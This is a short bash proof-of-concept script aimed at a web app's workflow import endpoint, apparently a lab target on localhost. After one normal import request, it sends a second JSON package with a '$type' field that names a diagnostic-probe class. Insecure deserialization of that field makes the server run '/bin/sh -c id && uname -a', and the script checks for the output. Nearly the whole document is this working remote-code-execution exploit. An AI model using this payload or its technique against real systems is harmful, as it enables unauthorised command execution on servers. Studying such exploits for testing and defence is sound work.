#!/usr/bin/env bash
set -euo pipefail

BASE_URL="${BASE_URL:-http://localhost:8080}"

echo "[*] Normal workflow import"
curl -sS -X POST "$BASE_URL/workflows/import" \
  --data-urlencode 'package={
    "batchId": "batch-normal",
    "sourceSystem": "supplier-portal",
    "steps": [
      {
        "invoiceNumber": "INV-2026-1001",
        "status": "Approved",
        "comment": "Approved by AP lead"
      }
    ],
    "metadata": {
      "importedBy": "ap-bot",
      "priority": "normal"
    }
  }' | grep -E 'updated|not found|Result'

echo
echo "[*] Deserialization RCE PoC"
curl -sS -X POST "$BASE_URL/workflows/import" \
  --data-urlencode 'package={
    "batchId": "batch-rce",
    "sourceSystem": "supplier-portal",
    "steps": [
      {
        "invoiceNumber": "INV-2026-1001",
        "status": "Approved",
        "comment": "Imported before metadata processing"
      }
    ],
    "metadata": {
      "$type": "InventoryPortal.Diagnostics.DiagnosticProbe, InventoryPortal",
      "Name": "connectivity-check",
      "Command": "/bin/sh",
      "Arguments": "-c \"id && uname -a\""
    }
  }' | grep -E 'uid=|Linux|Result'
